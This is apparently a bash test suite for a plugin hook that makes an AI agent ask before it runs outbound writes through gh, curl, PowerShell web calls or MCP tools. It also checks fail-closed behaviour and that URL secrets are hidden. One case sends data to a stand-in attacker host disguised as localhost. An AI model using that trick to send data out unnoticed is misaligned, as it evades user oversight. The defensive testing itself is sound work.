#!/usr/bin/env bash
# Tests for hooks/confirm-outbound.sh: writes to outside systems ask, reads pass, and a broken hook
# asks rather than passing. Nothing is sent: the hook only reads the command text.
# Exit 0 when every case passes.
set -euo pipefail

root=$(git rev-parse --show-toplevel)
hook="$root/plugins/maltar/hooks/confirm-outbound.sh"
t=$(mktemp -d "${TMPDIR:-/tmp}/maltar-test.XXXXXX")
trap 'rm -rf "$t"' EXIT
fails=0 count=0
# The hook's own JSON reader, so the tests need no jq.
# shellcheck source=../plugins/maltar/hooks/lib/platform.sh
. "$root/plugins/maltar/hooks/lib/platform.sh"
unset CLAUDE_PLUGIN_ROOT CLAUDE_PLUGIN_OPTION_CONFIRM_OUTBOUND CLAUDE_PLUGIN_OPTION_OUTBOUND_SKIP CLAUDE_PLUGIN_OPTION_OUTBOUND_ALWAYS_ASK

verdict() { # payload -> ask, pass, or the raw output
  local out
  out=$(printf '%s' "$1" | bash "${HOOK:-$hook}") || { echo "exit $?"; return; }
  if [[ -z $out ]]; then echo pass
  elif [[ $(hook_json_get hookSpecificOutput.permissionDecision <<<"$out") == ask ]]; then echo ask
  else echo "bad output: $out"; fi
}
json() { printf '%s\n' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g' | awk 'NR > 1 { printf "\\n" } { printf "%s", $0 }'; }
bash_call() { printf '{"tool_name":"Bash","tool_input":{"command":"%s"}}' "$(json "$1")"; }
ps_call() { printf '{"tool_name":"PowerShell","tool_input":{"command":"%s"}}' "$(json "$1")"; }
mcp_call() { printf '{"tool_name":"%s","tool_input":{"to":"a \\"b\\"\\nc"}}' "$1"; }
expect() { # wanted label payload
  local got
  count=$((count + 1))
  got=$(verdict "$3")
  if [[ $got == "$1" ]]; then echo "ok    $1  ${2//$'\n'/ }"; else echo "FAIL  wanted $1, got $got: $2"; fails=$((fails + 1)); fi
}

# Bash writes
while IFS= read -r c; do expect ask "$c" "$(bash_call "$c")"; done <<'CASES'
gh api -X POST repos/o/r/issues -f title=x
gh api repos/o/r/issues -f title=x
gh api -XDELETE repos/o/r/issues/1/labels/x
gh api --method=PATCH repos/o/r
gh api repos/o/r/issues --input body.json
gh api graphql -f query='mutation { addComment(input: {}) { id } }'
gh api graphql -F query=@q.graphql
gh pr comment 12 --body "looks good"
gh pr merge 12 --squash
gh -R o/r pr merge 12
gh issue create --title x --body y
gh issue comment 3 -b x
gh issue close 3
cd app && gh issue close 3
git status; gh pr merge 3
curl -X POST https://api.example.com/v1/x
curl "https://api.example.com/?a=1&b=2" -X POST
curl -sXPOST https://api.example.com
curl -d 'a=1' https://api.example.com
curl --json '{"a":1}' https://api.example.com
curl --data=x https://api.example.com
curl --request DELETE https://api.example.com/1
curl -F file=@x https://api.example.com
curl -d a=1 "$URL"
curl -d a=1 http://localhost:3000 https://api.example.com
wget --post-data=a=1 https://api.example.com
wget --method=PUT https://api.example.com
/usr/bin/curl -d a https://api.example.com
sudo -u me curl -d a https://api.example.com
FOO=1 curl -d a https://api.example.com
bash -c "curl -d a https://api.example.com"
bash -lc 'cd x && gh pr merge 1'
eval "gh pr merge 1"
echo "$(curl -d a https://api.example.com)"
x=`gh issue close 3`
if true; then gh issue close 3; fi
cat f | xargs -n1 gh issue close
echo it\'s && gh issue close 3
CASES
# Built from parts, because the scrub reads user@host as an email address.
at=@
expect ask "a remote host dressed up as localhost" "$(bash_call "curl -d a=1 http://localhost${at}evil.example.com/")"
expect ask "write after a heredoc with an apostrophe" "$(bash_call $'cat > f <<\'EOF\'\ndon\'t\nEOF\ngh issue close 3')"
expect ask "write whose body is a heredoc" "$(bash_call $'gh pr comment 1 --body "$(cat <<\'EOF\'\ndon\'t; stop (now)\nEOF\n)"')"
expect ask "continued line" "$(bash_call $'curl \\\n  -X POST \\\n  https://api.example.com')"
expect ask "write after a comment with an apostrophe" "$(bash_call $'# don\'t\ngh issue close 3')"

# Bash reads and local work
while IFS= read -r c; do expect pass "$c" "$(bash_call "$c")"; done <<'CASES'
ls -la
gh api repos/o/r/issues
gh api -X GET search/code -f q=foo
gh api graphql -f query='query { viewer { login } }'
gh pr view 12 --json body
gh pr create --draft --title x --body y
gh pr edit 12 --add-reviewer x
gh issue edit 3 --add-label maltar:in-progress
gh issue list --search "comment close"
curl https://api.example.com
curl -s -o out.json https://api.example.com
curl -G -d q=1 https://api.example.com
curl -I https://api.example.com
curl -X POST http://localhost:3000/api -d '{"a":1}'
curl -d a=1 127.0.0.1:8080/x
curl -H "X-Post: delete" https://api.example.com
wget https://example.com/file.tgz
git commit -m "docs: explain gh pr merge and curl -X POST"
echo 'gh issue close 3'
grep -rn "curl -d" docs
git push -u origin feat/x
CASES
expect pass "write named only inside a heredoc body" "$(bash_call $'cat > notes.md <<EOF\ngh issue close 3\nEOF')"

# PowerShell writes
while IFS= read -r c; do expect ask "PowerShell: $c" "$(ps_call "$c")"; done <<'CASES'
gh pr merge 12 --squash
GH.exe issue close 3
& gh pr merge 12
$r = gh issue create --title x --body y
$r=gh issue close 3
if ($?) { gh issue close 3 }
try{gh issue close 3}catch{}
1..3 | ForEach-Object { gh issue close $_ }
cd C:\work\; gh pr merge 1
Write-Output "it`"s"; gh pr merge 1
<# it's #> gh pr merge 1
gh api repos/{owner}/{repo}/issues -f title=x
Invoke-RestMethod -Uri https://api.example.com -Method Post -Body $b
irm https://api.example.com -me post
invoke-webrequest -Method:DELETE https://api.example.com/1
irm -Uri ("$base/x") -Method Post
$r = irm -Method Patch -Uri $url
(iwr https://api.example.com -Method Put).StatusCode
curl https://api.example.com -Method POST -Body 'a=1'
curl.exe -d a=1 https://api.example.com
irm @params
Invoke-Expression "gh pr merge 1"
pwsh -NoProfile -Command "gh pr merge 1"
bash -c "gh pr merge 1"
cmd /c "gh pr merge 1"
Start-Process gh -ArgumentList 'pr','merge','1'
Send-MailMessage -To a -Subject b
Invoke-RestMethod -Uri https://api.example.com/a -Headers @{A='1'; B='2'} -Method Post -Body $b
irm https://api.example.com -Headers @{ A = "Bearer $(Get-T)"; B = (Get-U) } -Method Post
if($?){gh pr merge 1}
foreach($n in 1..3){gh issue close $n}
$sb={gh pr merge 1}; & $sb
CASES
expect ask "PowerShell: a write after a table with a comment" "$(ps_call $'$h = @{\n  # user\'s token }\n  A = "1"\n}\ngh pr merge 1')"
expect ask "PowerShell: a comment between two headers" "$(ps_call $'irm https://api.example.com -Headers @{\n  A="1" # don\'t cache\n  B="2"\n} -Method Post')"
expect ask "PowerShell: headers on separate lines" "$(ps_call $'irm -Uri https://api.example.com -Headers @{\n  A = "1"\n  B = "2"\n} -Method Post')"
expect ask "PowerShell: a call continued with a backtick" "$(ps_call $'irm https://api.example.com `\n  -Method Post')"
expect ask "PowerShell: a write after a here-string with an apostrophe" "$(ps_call $'$b = @\'\ndon\'t\n\'@\ngh pr comment 1 --body $b')"
expect ask "PowerShell called from Bash" "$(bash_call "powershell.exe -Command \"irm https://api.example.com -Method Post\"")"

# PowerShell reads and local work
while IFS= read -r c; do expect pass "PowerShell: $c" "$(ps_call "$c")"; done <<'CASES'
Get-ChildItem -Recurse
gh pr view 12 --json body
$prs = gh pr list --json number | ConvertFrom-Json
gh api repos/{owner}/{repo}/issues
irm https://api.example.com
Invoke-WebRequest -Uri https://api.example.com -OutFile C:\tmp\x.zip -UseBasicParsing
curl https://api.example.com -OutFile x -TimeoutSec 5
irm -Uri http://localhost:3000/api -Method Post -Body $b
iwr https://api.example.com -Method Head
irm https://api.example.com -Headers @{A='1'; B='2'}
irm -Headers @{A='1'; B='2'} http://localhost:3000 -Method Post
$h = @{A='1'; B='gh pr merge 1'}
Write-Output 'gh issue close 3'
git commit -m "docs: explain gh pr merge and irm -Method Post"
# gh pr merge 1
CASES
expect pass "PowerShell: a write named only inside a here-string" "$(ps_call $'$b = @"\ngh issue close 3\n"@\nWrite-Output $b')"
if [[ ${OSTYPE:-} == msys* ]]; then
  for c in "gh.exe pr merge 1" "GH pr merge 1" "curl.exe -d a https://api.example.com" '"C:\Program Files\GitHub CLI\gh.exe" pr merge 1'; do
    expect ask "Windows: $c" "$(bash_call "$c")"
  done
fi

# MCP tools
for n in mcp__gmail__send_message mcp__slack__slack_send_message mcp__wiki__wiki-create-pages \
  mcp__linear__createIssue mcp__stripe__create_refund mcp__github__add_issue_comment \
  mcp__plugin_x_y__delete_record mcp__docs__find_and_replace mcp__gmail__reply mcp__db__execute_sql; do
  expect ask "$n" "$(mcp_call "$n")"
done
for n in mcp__gmail__search_threads mcp__github__get_comment mcp__slack__slack_list_user_channels \
  mcp__wiki__wiki-fetch mcp__stripe__listCustomers mcp__send__get_status mcp__playwright__browser_close; do
  expect pass "$n" "$(mcp_call "$n")"
done
expect pass "other tools" '{"tool_name":"Write","tool_input":{"file_path":"x"}}'

# Settings
export CLAUDE_PLUGIN_OPTION_OUTBOUND_SKIP="mcp__memory__* mcp__gmail__create_draft"
expect pass "skip list, by server" "$(mcp_call mcp__memory__create_entities)"
expect pass "skip list, by tool" "$(mcp_call mcp__gmail__create_draft)"
expect ask "a tool the skip list does not name" "$(mcp_call mcp__gmail__send_message)"
export CLAUDE_PLUGIN_OPTION_OUTBOUND_ALWAYS_ASK="mcp__bank__* mcp__memory__create_entities"
expect ask "always-ask list" "$(mcp_call mcp__bank__get_balance)"
expect ask "always-ask wins over skip" "$(mcp_call mcp__memory__create_entities)"
unset CLAUDE_PLUGIN_OPTION_OUTBOUND_SKIP CLAUDE_PLUGIN_OPTION_OUTBOUND_ALWAYS_ASK
CLAUDE_PLUGIN_OPTION_CONFIRM_OUTBOUND=false expect pass "turned off" "$(bash_call "gh pr merge 1")"

# A broken hook asks
mkdir -p "$t/a" "$t/b/lib"
cp "$hook" "$t/a/"
HOOK="$t/a/confirm-outbound.sh" expect ask "missing lib folder" "$(bash_call ls)"
cp "$hook" "$t/b/"; cp "$root/plugins/maltar/hooks/lib/platform.sh" "$t/b/lib/"
HOOK="$t/b/confirm-outbound.sh" expect ask "missing command parser" "$(bash_call "gh pr view 1")"
expect ask "malformed input" 'not json'

# The prompt never shows a secret from a URL
out=$(printf '%s' "$(bash_call "curl -d a 'https://user:hunter2${at}api.example.com/x?token=hunter2'")" | bash "$hook")
count=$((count + 1))
if grep -q hunter2 <<<"$out" || ! grep -q 'api.example.com/x' <<<"$out"; then echo "FAIL  secret in the prompt: $out"; fails=$((fails + 1)); else echo "ok    ask  the URL is shown without its secrets"; fi

echo "$((count - fails)) of $count passed"
((fails == 0))
